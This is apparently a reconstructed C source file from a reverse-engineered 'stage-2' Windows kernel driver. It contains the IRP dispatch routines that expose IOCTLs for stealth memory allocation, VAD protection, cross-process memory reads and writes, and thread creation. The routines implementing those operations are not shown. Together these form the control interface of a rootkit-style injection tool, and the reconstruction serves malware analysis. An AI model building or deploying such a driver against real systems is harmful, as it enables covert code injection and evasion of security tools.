/*
 * [OpenPotassium] Reconstructed 1:1 from B4 Stage-2 Kernel Driver (`embedded_potassium_driver_1.sys`)
 * Source SHA-256 : 821c6e34cfea0ef0ee75947b5e1e523ea260515605feebfdceffd808a7667c6f
 * Origin VA      : @0x140001c00..0x140001cfd, @0x140001d00..0x140001d1d, @0x140001d20..0x140001d40
 * Confidence     : ALTA (1.00 - 1:1 instruction match against x64 disassembly)
 * Pending Blocks : 0
 */

#include "driver_types.h"

// @0x140001d00..0x140001d1d: `IRP_MJ_CREATE` / `IRP_MJ_CLOSE`
NTSTATUS rdp_dispatch_create_close(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    UNREFERENCED_PARAMETER(DeviceObject);
    Irp->IoStatus.Status = STATUS_SUCCESS;      // @0x140001d07
    IofCompleteRequest(Irp, IO_NO_INCREMENT);   // @0x140001d10
    return STATUS_SUCCESS;                      // @0x140001d16
}

// @0x140001d20..0x140001d40: Default unhandled IRP dispatcher
NTSTATUS rdp_dispatch_unsupported(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    UNREFERENCED_PARAMETER(DeviceObject);
    Irp->IoStatus.Status = STATUS_NOT_SUPPORTED; // 0xC00000BB @0x140001d27
    IofCompleteRequest(Irp, IO_NO_INCREMENT);    // @0x140001d30
    return STATUS_NOT_SUPPORTED;                 // @0x140001d36
}

// @0x140001c00..0x140001cfd: `IRP_MJ_DEVICE_CONTROL` dispatcher
NTSTATUS rdp_dispatch_device_control(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    UNREFERENCED_PARAMETER(DeviceObject);
    PIO_STACK_LOCATION irp_sp = IoGetCurrentIrpStackLocation(Irp); // @0x140001c0a: [rdx + 0xB8]
    const uint32_t ioctl_code = irp_sp->Parameters.DeviceIoControl.IoControlCode;        // +0x18 @0x140001c1c
    const uint32_t input_len = irp_sp->Parameters.DeviceIoControl.InputBufferLength;     // +0x10 @0x140001c20
    void* sys_buf = Irp->AssociatedIrp.SystemBuffer;                                     // +0x18

    ULONG_PTR info_bytes = 0;                   // @0x140001c11 (r8d)
    NTSTATUS status = STATUS_INVALID_DEVICE_REQUEST; // 0xC0000010 @0x140001c17

    switch (ioctl_code) {                       // @0x140001c23..0x140001c46
        case IOCTL_RDP_PROTECT_VAD:             // 0x225914 @0x140001cb2
            if (!sys_buf) {
                status = STATUS_INVALID_PARAMETER; // 0xC000000D @0x140001cbb
            } else if (input_len != 0x18) {     // @0x140001cc2
                status = STATUS_INFO_LENGTH_MISMATCH; // 0xC0000004 @0x140001cd6
            } else {
                status = rdp_ioctl_protect_vad((RDP_PROTECT_VAD_REQ*)sys_buf); // @0x140001cc7
                info_bytes = 0x18;              // @0x140001ccc
            }
            break;

        case IOCTL_RDP_ALLOC_STEALTH:           // 0x225918 @0x140001c97
            if (!sys_buf) {
                status = STATUS_INVALID_PARAMETER;
            } else if (input_len != 0x30) {     // @0x140001ca0
                status = STATUS_INFO_LENGTH_MISMATCH;
            } else {
                status = rdp_ioctl_alloc_stealth((RDP_ALLOC_STEALTH_REQ*)sys_buf); // @0x140001ca5
                info_bytes = 0x30;              // @0x140001caa
            }
            break;

        case IOCTL_RDP_READ_MEMORY:             // 0x22591C @0x140001c82
            if (!sys_buf) {
                status = STATUS_INVALID_PARAMETER;
            } else if (input_len != 0x20) {     // @0x140001c8b
                status = STATUS_INFO_LENGTH_MISMATCH;
            } else {
                status = rdp_ioctl_read_memory((RDP_COPY_MEM_REQ*)sys_buf); // @0x140001c90
                info_bytes = 0x20;              // @0x140001c7a
            }
            break;

        case IOCTL_RDP_WRITE_MEMORY:            // 0x225920 @0x140001c67
            if (!sys_buf) {
                status = STATUS_INVALID_PARAMETER;
            } else if (input_len != 0x20) {     // @0x140001c70
                status = STATUS_INFO_LENGTH_MISMATCH;
            } else {
                status = rdp_ioctl_write_memory((RDP_COPY_MEM_REQ*)sys_buf); // @0x140001c75
                info_bytes = 0x20;              // @0x140001c7a
            }
            break;

        case IOCTL_RDP_CREATE_THREAD:           // 0x225924 @0x140001c42..0x140001c5a
            if (!sys_buf) {
                status = STATUS_INVALID_PARAMETER;
            } else if (input_len != 0x10) {     // @0x140001c55
                status = STATUS_INFO_LENGTH_MISMATCH;
            } else {
                status = rdp_ioctl_create_thread((RDP_CREATE_THREAD_REQ*)sys_buf); // @0x140001c5a
                info_bytes = 0x10;              // @0x140001c5f
            }
            break;

        default:
            break;
    }

    Irp->IoStatus.Information = info_bytes;     // @0x140001ce3
    Irp->IoStatus.Status = status;              // @0x140001ce7
    IofCompleteRequest(Irp, IO_NO_INCREMENT);   // @0x140001cea
    return status;                              // @0x140001cf0
}
